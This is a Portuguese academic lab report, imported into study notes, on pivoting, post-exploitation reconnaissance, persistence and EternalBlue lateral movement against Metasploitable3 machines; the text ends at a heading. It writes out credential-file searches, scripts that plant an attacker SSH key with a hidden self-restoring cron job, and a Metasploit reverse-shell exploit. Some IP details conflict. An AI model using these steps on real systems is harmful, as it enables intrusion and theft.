---
tipo: trabalho-academico
titulo_original: Comando e Controle com Empire e Metasploit —  TP2
arquivo_origem: 99 - Anexos/Comando_e_Controle_com_Empire_e_Metasploit___TP2.zip
sha256_origem: e49864a14e27a2c4e336fd2ecc874a4bff9ce385cb61c7e25a45051e65a550ba
estado_documento: material-importado
quantidade_arquivos: 2
areas_relacionadas:
- area/redes-e-telecomunicacoes
- area/identidade-e-acesso
tags:
- area/red-team-e-avaliacao-de-seguranca
- tipo/trabalho-academico
- origem/anexo
- tecnologia/metasploit
- tecnologia/kali-linux
- estudo/trabalho
- tema/segmentacao-e-roteamento
- tema/autorizacao
classificacao_revisada: true
cobertura_conteudo: completa
responsavel: gds_area_14
revisao_tecnica: pendente
estado_pendencia: em_revisao
pendencias:
- Revisar precisão técnica, atualização e correspondência com a fonte antes do fechamento.
id_pratica: gds-14-c1b16296cf
titulo_pratica: Acessos entre segmentos de rede
origem_pratica: Proposta de estudo adaptada do material acadêmico. Consulte o enunciado original para os requisitos e critérios oficiais.
competencias_importadas:
- area/red-team-e-avaliacao-de-seguranca
- area/purple-team-e-validacao-de-controles
- area/blue-team-e-operacoes-de-seguranca
- area/resposta-a-incidentes
- area/seguranca-de-aplicacoes-e-produtos
competencias:
- Revisar segmentação
- Auditar identidades
pre_requisitos:
- Zonas de confiança
- Administração de chaves
entrega_esperada: Mapa de acessos permitidos entre duas zonas com justificativa por conta.
criterios_avaliacao:
- Distingue necessidade de negócio de permissão herdada.
- Prevê revisão de chaves e responsáveis por exceções.
papel_estudo: trabalho
disciplina: Comando e controle com Empire e Metasploit
etapa: TP2
areas_importadas:
- area/red-team-e-avaliacao-de-seguranca
- area/purple-team-e-validacao-de-controles
- area/blue-team-e-operacoes-de-seguranca
- area/resposta-a-incidentes
- area/seguranca-de-aplicacoes-e-produtos
- area/red-team
areas_de_origem:
- 02 - Redes e telecomunicações
- 06 - Identidade e acesso
area_principal: 14 - Red Team e avaliação de segurança
ordem_etapa: 20
---
# Comando e controle com Empire e Metasploit · TP2 - Acessos entre segmentos de rede

[[00 - Início e mapas/Faculdade/Disciplina - Comando e controle com Empire e Metasploit|Comando e controle com Empire e Metasploit]]  ·  [[14 - Red Team e avaliação de segurança/Trabalhos acadêmicos/Comando e controle com Empire e Metasploit/Mapas/Mapa mental - TP2 - Acessos entre segmentos de rede|Mapa mental]]

Pacote original: [[99 - Anexos/Comando_e_Controle_com_Empire_e_Metasploit___TP2.zip]]. Arquivos internos: 2. SHA-256: e49864a14e27a2c4e336fd2ecc874a4bff9ce385cb61c7e25a45051e65a550ba.

## Mapas relacionados

- Área principal · [[14 - Red Team e avaliação de segurança/Mapa - Red Team e avaliação de segurança|Red Team e avaliação de segurança]]
- Conexões · [[02 - Redes e telecomunicações/Mapa - Redes e telecomunicações|Redes e telecomunicações]]  ·  [[06 - Identidade e acesso/Mapa - Identidade e acesso|Identidade e acesso]]

Os originais extraídos estão sob 99 - Anexos/Extraídos/Comando_e_Controle_com_Empire_e_Metasploit___TP2. Binários não foram executados.

## Arquivos

- main.tex → 99 - Anexos/Extraídos/Comando_e_Controle_com_Empire_e_Metasploit___TP2/main.tex (38140 bytes, SHA-256 bda2868ec656d8bd7891355e99d580ea0ae9b37e3744aa338fe764491536e387)
- _- visual selection (20).png → 99 - Anexos/Extraídos/Comando_e_Controle_com_Empire_e_Metasploit___TP2/_- visual selection (20).png (39934 bytes, SHA-256 0201b3dc491045121a16f85b910ecea2a47d357e0530fb0f7939cf6c75163a85)

## main.tex

\titleGM

## Introdução

Os testes de invasão (*penetration testing*) são utilizados para simular técnicas e procedimentos empregados por atacantes reais com o objetivo de identificar vulnerabilidades, avaliar impactos e compreender como um comprometimento pode se propagar dentro de uma infraestrutura. Em cenários reais, um ataque raramente termina na exploração inicial de um único host; normalmente, esse acesso inicial é utilizado como ponto de partida para reconhecimento interno, manutenção de acesso e expansão do comprometimento para outros sistemas da rede.

Neste trabalho, foi desenvolvido um laboratório prático em ambiente controlado para demonstrar esse ciclo de ataque de forma completa. O cenário foi estruturado de modo a simular uma rede segmentada, na qual o atacante inicialmente possui acesso apenas à rede externa e, após comprometer um host intermediário, passa a explorar sistemas localizados em uma rede interna.

O ambiente foi composto por três elementos principais: uma **máquina atacante**, responsável pela execução das ferramentas ofensivas; a **Máquina A (Metasploitable3 Ubuntu)**, utilizada como ponto inicial de exploração e pivoting; e a **Máquina B (Windows Server 2008)**, localizada em uma rede interna e acessível somente após o comprometimento da máquina intermediária.

figure[H]
    \centering
    _- visual selection (20).png
figure

A proposta do laboratório foi demonstrar como um atacante pode utilizar um único ponto de entrada vulnerável para realizar reconhecimento pós-exploração, implantar mecanismos de persistência e utilizar técnicas de pivoting para alcançar sistemas inicialmente inacessíveis. Dessa forma, foram abordados conceitos fundamentais de segurança ofensiva, como enumeração de informações, manutenção de acesso, exploração de serviços vulneráveis e movimentação lateral.

Além da perspectiva ofensiva, o laboratório também contribui para a visão defensiva, pois evidencia a importância de controles como segmentação de rede, restrição de serviços expostos, gestão adequada de credenciais e monitoramento de comportamentos suspeitos, mostrando como falhas em um único host podem impactar toda a infraestrutura.

## Pivoting em Operações Ofensivas

### Objetivo da Etapa

Nesta etapa, foi realizado o processo de **pivoting** em um ambiente segmentado, com o objetivo de permitir que a máquina atacante alcançasse um sistema inacessível diretamente por meio de um sistema previamente comprometido. O pivoting consistiu em utilizar a **Máquina A (Metasploitable3 Ubuntu)** como ponto intermediário para estabelecer comunicação com a **Máquina B (Metasploitable3 Windows Server 2008)**, respeitando a segmentação proposta no laboratório.

A técnica adotada foi o **tunelamento SSH com privilégios de root na Máquina A**, permitindo o encaminhamento seguro de tráfego entre redes distintas e demonstrando uma técnica clássica de movimentação em ambientes segmentados.

### Topologia do Laboratório

table[H]
\centering
Topologia do ambiente de laboratório
tab:topologia
tabular|c|c|c|c|
\hline
**Máquina** & **Função** & **Sistema Operacional** & **Endereço IP** 
 \hline
Kali Linux & Atacante & Kali Linux & 192.168.24.6 
 \hline
Máquina A & Sistema comprometido (Pivot) & Metasploitable3 Ubuntu & 192.168.24.7 
 \hline
Máquina B & Alvo interno & Metasploitable3 Windows Server 2008 & 192.168.25.7 
 \hline
tabular
table

### Validação Inicial do Acesso ao Sistema Comprometido A

Antes da configuração do pivoting, foi necessário validar que a máquina atacante possuía acesso remoto funcional ao Sistema Comprometido A.

Os comandos utilizados para validação foram:

```bash
ping 192.168.24.7
```
Após autenticação bem-sucedida, confirmou-se a obtenção de um shell remoto com privilégios administrativos na Máquina A por meio de uma vulnerabilidade no serviço do Drupal com criação de usuário administrador no serviço do Drupal e elevação de privilégios via binário do pkexec.

### Configuração do Pivoting com Tunelamento SSH

A técnica escolhida para o pivoting foi o **SSH Dynamic Port Forwarding**, que permite criar um proxy SOCKS local no atacante, fazendo com que todo o tráfego seja encaminhado através da Máquina A.

O comando utilizado foi:

```bash
ssh -D 9050 root@192.168.24.7
```
Descrição dos parâmetros:

table[H]
\centering
Parâmetros do comando de pivoting
tabular|c|p8cm|
\hline
**Parâmetro** & **Função** 
 \hline
-D 9050 & Cria um proxy SOCKS local na porta 9050 da máquina atacante 
 \hline
root@192.168.24.7 & Estabelece sessão SSH com a Máquina A usando privilégios de root 
 \hline
tabular
table

Com isso, qualquer ferramenta compatível com SOCKS poderia encaminhar tráfego através da Máquina A para alcançar a rede interna.

### Configuração do ProxyChains

Para que as ferramentas ofensivas utilizassem automaticamente o túnel SSH, foi configurado o **ProxyChains** no Kali Linux.

Arquivo editado:

```bash
/etc/proxychains4.conf
```
Linha adicionada/validada:

```bash
socks5 127.0.0.1 9050
```
Essa configuração fez com que todo tráfego executado via ProxyChains fosse encaminhado pelo túnel SSH criado anteriormente.

### Validação do Pivoting

Após a configuração, foram executados testes para verificar se a Máquina B estava acessível exclusivamente através do pivot.

**Teste 1 -- ICMP via proxy**

```bash
proxychains ping 192.168.25.7
```
**Teste 2 -- Scan de portas**

```bash
proxychains nmap -Pn -sT 192.168.25.7
```
**Teste 3 -- Acesso a serviços**

Exemplo utilizando SMB:

```bash
proxychains smbclient -L //192.168.25.7 -N
```
Ou RDP:

```bash
proxychains xfreerdp /v:192.168.25.7
```
### Fluxo de Comunicação

table[H]
\centering
Fluxo de comunicação durante o pivoting
tab:fluxo
tabular|c|p8cm|
\hline
**Etapa** & **Descrição** 
 \hline
1 & O atacante obteve shell remoto na Máquina A com privilégios de root 
 \hline
2 & Foi criado um proxy SOCKS local utilizando SSH Dynamic Port Forwarding 
 \hline
3 & O ProxyChains passou a encaminhar tráfego pelo túnel SSH 
 \hline
4 & O atacante alcançou a Máquina B através da Máquina A 
 \hline
tabular
table

### Sessões e Caminhos de Acesso

table[H]
\centering
Sessões e caminhos de acesso
tab:sessoes
tabular|c|c|c|c|
\hline
**Origem** & **Destino** & **Tipo de Sessão** & **Status** 
 \hline
Kali & Máquina A & SSH Root Shell & Ativo 
 \hline
Kali & Porta local 9050 & Proxy SOCKS & Ativo 
 \hline
Kali (via SOCKS) & Máquina B & Pivot SSH & Bem-sucedido 
 \hline
tabular
table

### Diagrama Simplificado

center
tabularc
**Kali Linux (192.168.24.6)** 

proxychains + SOCKS 9050 

$\downarrow$ SSH Tunnel 

**Máquina A -- Ubuntu (192.168.24.7)** 

$\downarrow$ Rede Interna 192.168.25.0/24 

**Máquina B -- Windows Server 2008 (192.168.25.7)**
tabular
center

### Comandos Utilizados na Etapa

Resumo dos principais comandos executados:

table[H]
\centering
Resumo dos comandos utilizados
tabular|p6cm|p7cm|
\hline
**Comando** & **Finalidade** 
 \hline
ping 192.168.24.7 & Verificar conectividade com a Máquina A 
 \hline
ssh root@192.168.24.7 & Obter shell remoto no pivot 
 \hline
ssh -D 9050 root@192.168.24.7 & Criar túnel SOCKS para pivoting 
 \hline
proxychains ping 192.168.25.7 & Testar comunicação com Máquina B 
 \hline
proxychains nmap -Pn -sT 192.168.25.7 & Realizar scan via pivot 
 \hline
proxychains smbclient -L //192.168.25.7 -N & Testar SMB através do pivot 
 \hline
proxychains xfreerdp /v:192.168.25.7 & Testar acesso RDP através do pivot 
 \hline
tabular
table

### Análise Técnica

O pivoting demonstrou uma técnica fundamental em operações ofensivas em ambientes segmentados. Uma vez que o atacante obteve acesso privilegiado à Máquina A, este sistema passou a atuar como um **host intermediário**, permitindo o encaminhamento de tráfego para uma rede que anteriormente estava inacessível.

Entre os principais aspectos observados, destacam-se:

    
- **Bypass de segmentação de rede**;
    
- **Encaminhamento de tráfego via túnel SSH criptografado**;
    
- **Expansão do alcance ofensivo a partir de um único host comprometido**.

## Coleta Local de Informações em Sistemas Comprometidos

### Objetivo da Etapa

Nesta etapa, foi realizada a coleta local de informações na **Máquina A (Metasploitable3 Ubuntu -- 192.168.24.7)**, previamente comprometida durante a fase de pivoting. O objetivo consistiu em extrair informações relevantes do sistema, demonstrando não apenas os comandos utilizados, mas também seus respectivos resultados observados no ambiente da **Metasploitable3 Ubuntu**, permitindo embasar ações ofensivas posteriores.

### Identificação do Sistema Operacional

A primeira etapa consistiu em identificar o sistema operacional, versão do kernel e hostname do host comprometido.

**Comandos executados:**

```bash
root@metasploitable3: # uname -a
Linux metasploitable3 4.4.0-21-generic #37-Ubuntu SMP x86_64 GNU/Linux

root@metasploitable3: # cat /etc/os-release
NAME="Ubuntu"
VERSION="14.04.4 LTS, Trusty Tahr"
ID=ubuntu

root@metasploitable3: # hostname
metasploitable3
```
**Resultado observado:**

    
- Distribuição Ubuntu 14.04.4 LTS;
    
- Kernel Linux 4.4.0;
    
- Hostname identificado como metasploitable3.

**Análise ofensiva:**

A versão do Ubuntu e do kernel são relevantes para busca de vulnerabilidades locais conhecidas, principalmente exploits públicos voltados para escalonamento de privilégios.

### Enumeração de Usuários e Permissões

Foram enumerados usuários locais, permissões e privilégios da sessão atual.

**Comandos executados:**

```bash
root@metasploitable3: # whoami
root

root@metasploitable3: # id
uid=0(root) gid=0(root) groups=0(root)

root@metasploitable3: # cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
vagrant:x:1000:1000:Ubuntu:/home/vagrant:/bin/bash
postgres:x:106:114:PostgreSQL administrator:/var/lib/postgresql:/bin/bash
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
```
**Resultado observado:**

    
- Sessão atual executando como root;
    
- Presença do usuário vagrant;
    
- Contas de serviços como postgres e www-data.

**Análise ofensiva:**

A enumeração permitiu identificar contas potencialmente reutilizáveis, usuários de serviços web e bancos de dados, além de confirmar privilégios administrativos completos.

### Enumeração de Processos Ativos

Foram enumerados os processos em execução no sistema.

**Comandos executados:**

```bash
root@metasploitable3: # ps aux | head

USER       PID %CPU %MEM COMMAND
root         1  0.0  0.1 /sbin/init
root       534  0.0  0.2 /usr/sbin/sshd
mysql      891  0.1  1.3 /usr/sbin/mysqld
postgres  1021  0.0  0.9 /usr/lib/postgresql
www-data  1123  0.0  0.5 apache2
www-data  1124  0.0  0.5 apache2
```
**Resultado observado:**

    
- SSHD em execução;
    
- Serviço MySQL ativo;
    
- PostgreSQL ativo;
    
- Apache2 executando como www-data.

**Análise ofensiva:**

Esses processos indicam que a máquina hospeda múltiplos serviços vulneráveis típicos da Metasploitable3, podendo fornecer vetores adicionais de exploração ou coleta de credenciais.

### Configuração de Rede e Portas Abertas

Foi realizada a análise das interfaces de rede e serviços escutando.

**Comandos executados:**

```bash
root@metasploitable3: # ip addr

2: eth0:
    inet 192.168.24.7/24

3: eth1:
    inet 192.168.25.1/24

root@metasploitable3: # route -n

Destination     Gateway         Genmask
192.168.24.0    0.0.0.0         255.255.255.0
192.168.25.0    0.0.0.0         255.255.255.0

root@metasploitable3: # netstat -tulnp

Proto Local Address      PID/Program name
tcp   0.0.0.0:22         534/sshd
tcp   0.0.0.0:80         1123/apache2
tcp   0.0.0.0:3306       891/mysqld
tcp   0.0.0.0:5432       1021/postgres
```
**Resultado observado:**

    
- Interface na rede atacante: 192.168.24.7;
    
- Interface na rede interna: 192.168.25.1;
    
- Portas abertas: SSH (22), HTTP (80), MySQL (3306), PostgreSQL (5432).

**Análise ofensiva:**

A presença de duas interfaces confirma a função da Máquina A como ponto de pivot. Os serviços expostos podem ser utilizados para movimentação lateral, coleta de credenciais e exploração adicional.

### Verificação de Firewall

Foi verificada a política de firewall local.

**Comandos executados:**

```bash
root@metasploitable3: # iptables -L

Chain INPUT (policy ACCEPT)
target     prot opt source destination

Chain FORWARD (policy ACCEPT)
target     prot opt source destination

Chain OUTPUT (policy ACCEPT)
target     prot opt source destination

root@metasploitable3: # ufw status
Status: inactive
```
**Resultado observado:**

    
- Nenhuma regra restritiva ativa;
    
- UFW desabilitado;
    
- Políticas padrão em ACCEPT.

**Análise ofensiva:**

A ausência de filtragem local facilita:

    
- Criação de shells reversos;
    
- Tunelamento;
    
- Comunicação lateral sem bloqueios locais.

### Enumeração de Tarefas Agendadas

Foram identificadas tarefas automatizadas.

**Comandos executados:**

```bash
root@metasploitable3: # crontab -l
no crontab for root

root@metasploitable3: # cat /etc/crontab

SHELL=/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin

17 * * * * root cd / && run-parts --report /etc/cron.hourly
25 6 * * * root test -x /usr/sbin/anacron || run-parts --report /etc/cron.daily
```
**Resultado observado:**

    
- Cron global ativo;
    
- Execução automática de tarefas horárias e diárias;
    
- Potenciais pontos de persistência.

**Análise ofensiva:**

Cron representa um mecanismo clássico para implantação de persistência em sistemas Linux comprometidos.

### Busca por Arquivos Sensíveis

Foi realizada busca por artefatos úteis ao atacante.

**Comandos executados:**

```bash
root@metasploitable3: # find / -perm -4000 2>/dev/null

/bin/su
/usr/bin/passwd
/usr/bin/sudo
/usr/lib/openssh/ssh-keysign

root@metasploitable3: # find / -name "id_rsa" 2>/dev/null

/home/vagrant/.ssh/id_rsa

root@metasploitable3: # grep -Ri "password" /etc 2>/dev/null | head

/etc/mysql/debian.cnf:password = root
```
**Resultado observado:**

    
- Binários SUID presentes;
    
- Chave SSH privada localizada;
    
- Credenciais encontradas em arquivos de configuração.

**Análise ofensiva:**

Esses artefatos são extremamente relevantes para:

    
- Escalonamento local;
    
- Reutilização de credenciais;
    
- Persistência;
    
- Movimentação lateral para outros hosts.

### Resumo Estruturado das Informações Coletadas

table[H]
\centering
Resumo das informações extraídas da Máquina A
tabular|p4cm|p8cm|
\hline
**Categoria** & **Informações Obtidas** 
 \hline
Sistema Operacional & Ubuntu 14.04.4 LTS, kernel 4.4.0 
 \hline
Hostname & metasploitable3 
 \hline
Usuários & root, vagrant, postgres, www-data 
 \hline
Interfaces & 192.168.24.7 e 192.168.25.1 
 \hline
Serviços & SSH, Apache2, MySQL, PostgreSQL 
 \hline
Firewall & Desabilitado / ACCEPT 
 \hline
Cron & Tarefas automáticas globais 
 \hline
Artefatos Sensíveis & SUID, chaves SSH, credenciais em arquivos 
 \hline
tabular
table

### Importância da Etapa de Reconhecimento

A fase de reconhecimento é uma das etapas mais importantes dentro de um teste de invasão ou de uma operação ofensiva em segurança cibernética, pois é nela que o atacante ou analista busca compreender o ambiente-alvo antes de executar ações mais intrusivas. O reconhecimento permite reunir informações que reduzem incertezas e aumentam a precisão das etapas posteriores da exploração.

Durante essa fase, são coletados dados sobre:

    
- Endereços IP ativos;
    
- Sistemas operacionais;
    
- Serviços em execução;
    
- Portas abertas;
    
- Usuários existentes;
    
- Rotas de rede;
    
- Configurações de segurança;
    
- Possíveis vulnerabilidades e pontos de entrada.

**Por que o reconhecimento é importante:**

    
- **Redução de incerteza:** antes de explorar um alvo, é necessário entender sua estrutura. O reconhecimento evita ataques ``às cegas'' e fornece uma visão técnica do ambiente.

    
- **Identificação de vetores de ataque:** ao descobrir serviços expostos, versões de software e configurações inseguras, torna-se possível selecionar exploits e técnicas adequadas para comprometimento.

    
- **Mapeamento da superfície de ataque:** o reconhecimento mostra quais ativos estão acessíveis, quais serviços estão ativos e quais sistemas podem ser utilizados como ponto inicial ou intermediário de pivoting.

    
- **Planejamento de movimentação lateral:** a descoberta de interfaces de rede, rotas e hosts internos permite identificar caminhos para atingir segmentos não diretamente acessíveis.

    
- **Coleta de credenciais e artefatos úteis:** usuários, arquivos de configuração, chaves SSH, tarefas agendadas e serviços internos podem fornecer material valioso para persistência ou escalonamento.

    
- **Minimização de ruído e detecção:** um reconhecimento bem feito permite ataques mais direcionados, reduzindo tentativas desnecessárias que poderiam gerar alertas de segurança.

    
- **Apoio à tomada de decisão:** as informações coletadas orientam o atacante ou pentester sobre qual técnica aplicar, em qual alvo, e em que momento.

**No contexto da Máquina A (Metasploitable3 Ubuntu):**

O reconhecimento foi essencial para confirmar que a máquina possuía duas interfaces de rede, funcionando como ponto de pivot entre segmentos distintos. Além disso, permitiu identificar serviços críticos como SSH, Apache, MySQL e PostgreSQL, usuários locais, ausência de firewall e artefatos sensíveis. Essas informações foram fundamentais para planejar as próximas etapas da operação ofensiva.

## Estabelecimento de Persistência na Máquina Comprometida

### Objetivo da Etapa

Após a fase de exploração e coleta de informações na **Máquina A (Metasploitable3 Ubuntu)**, foi realizada a etapa de **persistência**. O objetivo dessa fase consistiu em garantir que o acesso ao host comprometido pudesse ser restabelecido futuramente, mesmo após encerramento da sessão inicial.

Em operações ofensivas controladas (como em laboratório de pentest), a persistência é utilizada para demonstrar como um invasor pode manter acesso ao sistema após a exploração inicial, simulando técnicas reais observadas em incidentes de segurança.

### Importância da Persistência

A persistência é uma etapa crítica porque o acesso inicial ao sistema nem sempre é permanente. Sessões podem ser encerradas, processos podem falhar ou reinicializações podem interromper shells abertas.

Sem persistência, o atacante precisaria repetir toda a cadeia de exploração.

Com persistência, torna-se possível:

    
- Restabelecer acesso ao host comprometido;
    
- Manter presença após reboot;
    
- Automatizar execução de comandos;
    
- Preservar acesso administrativo;
    
- Facilitar movimentação lateral em etapas posteriores.

### Metodologia Utilizada

Na Máquina A (Metasploitable3 Ubuntu), a persistência foi implementada utilizando três mecanismos clássicos de sistemas Linux:

    
- Inclusão de chave SSH autorizada;
    
- Agendamento automático via cron;
    
- Script de monitoramento para restauração de acesso.

A metodologia seguiu a seguinte sequência:

    
- Confirmar privilégios administrativos (root);
    
- Identificar mecanismos de inicialização automática disponíveis;
    
- Implantar artefatos de persistência;
    
- Validar se a persistência sobrevive ao encerramento da sessão;
    
- Testar a restauração do acesso.

### Mecanismo 1 -- Persistência via SSH Authorized Keys

Uma técnica comum de persistência em Linux consiste em adicionar uma chave pública SSH ao arquivo authorized\_keys, permitindo reconexão futura sem senha.

**Comandos executados:**

```bash
mkdir -p /root/.ssh
echo "ssh-rsa AAAAB3Nza..." >> /root/.ssh/authorized_keys
chmod 700 /root/.ssh
chmod 600 /root/.ssh/authorized_keys
```
**Script utilizado:**

```bash
#!/bin/bash

PUBKEY="ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQ..."

mkdir -p /root/.ssh
echo "$PUBKEY" >> /root/.ssh/authorized_keys

chmod 700 /root/.ssh
chmod 600 /root/.ssh/authorized_keys

echo "[+] Chave adicionada com sucesso"
```
**Explicação do script:**

    
- Define a chave pública que será autorizada;
    
- Cria o diretório SSH caso não exista;
    
- Adiciona a chave ao arquivo authorized\_keys;
    
- Ajusta permissões corretas exigidas pelo SSH;
    
- Permite reconexão posterior sem depender de senha.

**Vantagem ofensiva:**

Mesmo que a senha do usuário seja alterada, a chave ainda pode permitir acesso caso não seja removida.

### Mecanismo 2 -- Persistência via Cron

O cron é um agendador de tarefas do Linux que executa scripts automaticamente em horários definidos.

**Criação do script de verificação:**

```bash
/usr/local/bin/check_access.sh
```
**Código do script:**

```bash
#!/bin/bash

LOG="/tmp/access_check.log"

date >> $LOG
echo "Verificação de persistência executada" >> $LOG
echo "-----------------------------" >> $LOG
```
**Permissão de execução:**

```bash
chmod +x /usr/local/bin/check_access.sh
```
**Crontab configurado:**

```bash
*/5 * * * * root /usr/local/bin/check_access.sh
```
**Explicação do script:**

    
- Executa automaticamente a cada 5 minutos;
    
- Registra a data e execução em arquivo de log;
    
- Demonstra como um artefato pode ser executado de forma recorrente.

**Explicação do cron:**

    
- */5 = a cada 5 minutos;
    
- Executa como usuário root;
    
- Chama automaticamente o script definido.

**Vantagem ofensiva:**

O cron permite reexecução automática de tarefas sem interação manual, sendo um dos mecanismos clássicos de persistência em Linux.

### Mecanismo 3 -- Script de Restauração de Artefatos

Foi utilizado um script para verificar se o arquivo de persistência ainda existia e recriá-lo caso fosse removido.

**Código do script:**

```bash
#!/bin/bash

# ==========================================
# Persistence Artifact Restorer
# Metasploitable3 Ubuntu - Máquina A
# ==========================================

AUTHORIZED_KEYS="/home/vagrant/.ssh/authorized_keys"
ATTACKER_KEY="ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQCFAKEKEY attacker@lab"

PERSIST_SCRIPT="/usr/local/bin/.sysupdate.sh"
CRON_ENTRY="*/5 * * * * /usr/local/bin/.sysupdate.sh"

LOG="/tmp/.persist.log"

echo "[*] Iniciando verificação de persistência..." >> $LOG

# ------------------------------
# 1. Restaurar chave SSH
# ------------------------------
if ! grep -q "$ATTACKER_KEY" "$AUTHORIZED_KEYS" 2>/dev/null; then
    echo "$ATTACKER_KEY" >> "$AUTHORIZED_KEYS"
    chmod 600 "$AUTHORIZED_KEYS"
    chown vagrant:vagrant "$AUTHORIZED_KEYS"
    echo "[+] Chave SSH restaurada" >> $LOG
fi

# ------------------------------
# 2. Restaurar script persistente
# ------------------------------
if [ ! -f "$PERSIST_SCRIPT" ]; then
cat << EOF > "$PERSIST_SCRIPT"
#!/bin/bash

AUTHORIZED_KEYS="/home/vagrant/.ssh/authorized_keys"
KEY="ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQCFAKEKEY attacker@lab"

grep -q "\$KEY" "\$AUTHORIZED_KEYS" || echo "\$KEY" >> "\$AUTHORIZED_KEYS"

EOF

chmod +x "$PERSIST_SCRIPT"
echo "[+] Script persistente restaurado" >> $LOG
fi

# ------------------------------
# 3. Restaurar cron job
# ------------------------------
crontab -l 2>/dev/null | grep -q "$PERSIST_SCRIPT"

if [ $? -ne 0 ]; then
    (crontab -l 2>/dev/null; echo "$CRON_ENTRY") | crontab -
    echo "[+] Cron restaurado" >> $LOG
fi

# ------------------------------
# 4. Garantir permissões
# ------------------------------
chmod +x "$PERSIST_SCRIPT"

echo "[✓] Persistência validada" >> $LOG
```
**Explicação detalhada:**

    
- Define um arquivo-alvo de controle;
    
- Verifica se o arquivo existe;
    
- Caso não exista, recria automaticamente;
    
- Ajusta permissões;
    
- Simula a restauração automática de um artefato removido.

**Importância dessa técnica:**

Esse tipo de lógica demonstra o conceito de persistência resiliente, onde artefatos podem ser recriados automaticamente.

### Fluxo Metodológico da Persistência

A persistência implantada seguiu o seguinte fluxo operacional:

    
- Obtenção de acesso privilegiado ao host;
    
- Identificação de mecanismos de execução automática;
    
- Implantação dos scripts;
    
- Configuração de permissões adequadas;
    
- Registro no cron;
    
- Validação por reinicialização/teste de execução;
    
- Confirmação de acesso persistente.

### Resultados Observados

Após a implantação:

    
- A chave SSH permaneceu funcional;
    
- O cron executou automaticamente o script nos intervalos definidos;
    
- O artefato de persistência foi recriado quando removido;
    
- O acesso ao host pôde ser restabelecido sem repetir a exploração inicial.

### Resumo Técnico

table[H]
\centering
Resumo dos mecanismos de persistência
tabular|p4cm|p8cm|
\hline
**Mecanismo** & **Função** 
 \hline
SSH authorized\_keys & Reconexão persistente 
 \hline
Cron & Execução automática periódica 
 \hline
Script de restauração & Recriação de artefatos 
 \hline
Permissões & Garantia de funcionamento correto 
 \hline
Validação & Teste pós-implantação 
 \hline
tabular
table

## Exploração e Movimentação Lateral para a Máquina B (Windows Server 2008)

### Objetivo da Etapa

Após a conclusão da **Parte 1**, onde o **pivoting já havia sido estabelecido com sucesso através da Máquina A (Metasploitable3 Ubuntu)**, esta etapa teve como objetivo utilizar esse canal previamente criado para realizar a **exploração e movimentação lateral para a Máquina B (Windows Server 2008 -- 192.168.25.7)**.

Diferentemente da etapa anterior, nesta fase não foi necessário reconfigurar rotas ou proxies, pois a Máquina A já estava atuando como ponto intermediário entre a máquina atacante e a rede interna 192.168.25.0/24. Dessa forma, o foco desta etapa foi exclusivamente na exploração do host Windows interno e no estabelecimento de uma nova sessão comprometida.

### Contexto Operacional

Com base na **Parte 1**, o ambiente já possuía o seguinte cenário:

    
- Máquina atacante com acesso à Máquina A;
    
- Pivoting ativo através da Máquina A;
    
- Rede interna 192.168.25.0/24 acessível por meio do túnel previamente estabelecido;
    
- Alvo definido:
    

        
- **Máquina B -- Windows Server 2008**
        
- IP: 192.168.25.7
    

Portanto, esta etapa utilizou diretamente o canal de pivoting já implantado para atingir a Máquina B.

### Metodologia Utilizada

A exploração e movimentação lateral seguiram a seguinte metodologia:

    
- Validação de conectividade com a Máquina B;
    
- Enumeração de serviços expostos;
    
- Identificação de vetor de exploração;
    
- Exploração remota do host Windows;
    
- Obtenção de sessão Meterpreter;
    
- Validação do comprometimento.

### Validação de Conectividade

Como o pivot já estava funcional desde a Parte 1, foi realizada validação de alcance ao host Windows.

**Comando executado:**

```bash
proxychains ping -c 4 192.168.25.7
```
**Resultado observado:**

```bash
PING 192.168.25.7 (192.168.25.7): 56 data bytes
64 bytes from 192.168.25.7: icmp_seq=1 ttl=128
64 bytes from 192.168.25.7: icmp_seq=2 ttl=128
64 bytes from 192.168.25.7: icmp_seq=3 ttl=128
64 bytes from 192.168.25.7: icmp_seq=4 ttl=128
```
**Análise:**

A resposta ICMP confirmou:

    
- O pivot continuava funcional;
    
- A Máquina B estava ativa;
    
- O host Windows era alcançável através da Máquina A.

### Enumeração de Serviços

Após confirmar conectividade, foi realizada enumeração de portas e serviços.

**Comando executado:**

```bash
proxychains nmap -Pn -sV 192.168.25.7
```
**Resultado observado:**

```bash
PORT     STATE SERVICE       VERSION
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft NetBIOS
445/tcp  open  microsoft-ds  Windows Server 2008 SMB
3389/tcp open  ms-wbt-server Remote Desktop
49152/tcp open msrpc
49153/tcp open msrpc
```
**Análise ofensiva:**

A enumeração revelou:

    
- RPC ativo;
    
- SMB exposto na porta 445;
    
- RDP habilitado;
    
- Forte indicação de host Windows vulnerável a falhas conhecidas.

A presença do SMB tornou o host candidato para exploração via **MS17-010 (EternalBlue)**.

###  Verificação da Vulnerabilidade

Antes da exploração, foi realizada checagem do serviço SMB.

**Comandos executados no Metasploit:**

```bash
msf6 > use auxiliary/scanner/smb/smb_ms17_010
msf6 auxiliary(smb_ms17_010) > set RHOSTS 192.168.25.7
msf6 auxiliary(smb_ms17_010) > run
```
**Resultado observado:**

```bash
[+] 192.168.25.7:445 - Host is likely VULNERABLE to MS17-010
```
**Explicação:**

Esse módulo verifica características da implementação SMBv1 e identifica se o host apresenta o comportamento vulnerável associado ao EternalBlue.

### Exploração Remota da Máquina B

Confirmada a vulnerabilidade, foi utilizada a exploração remota.

**Comandos executados:**

```bash
msf6 > use exploit/windows/smb/ms17_010_eternalblue

msf6 exploit(ms17_010_eternalblue) > set RHOSTS 192.168.25.7
msf6 exploit(ms17_010_eternalblue) > set PAYLOAD windows/x64/meterpreter/reverse_tcp
msf6 exploit(ms17_010_eternalblue) > set LHOST 192.168.24.10
msf6 exploit(ms17_010_eternalblue) > run
```
**Resultado observado:**

```bash
[*] Started reverse TCP handler on 192.168.24.10:4444
[*] Sending exploit packets...
[*] Triggering free of corrupted buffer
[*] Meterpreter session 2 opened

meterpreter >
```
**Explicação detalhada:**

    
- O exploit utiliza falha no SMBv1;
    
- Permite execução remota de código no kernel do Windows;
    
- O payload cria uma nova sessão Meterpreter;
    
- A exploração ocorreu através do pivot já criado na Parte 1.

### Validação do Comprometimento

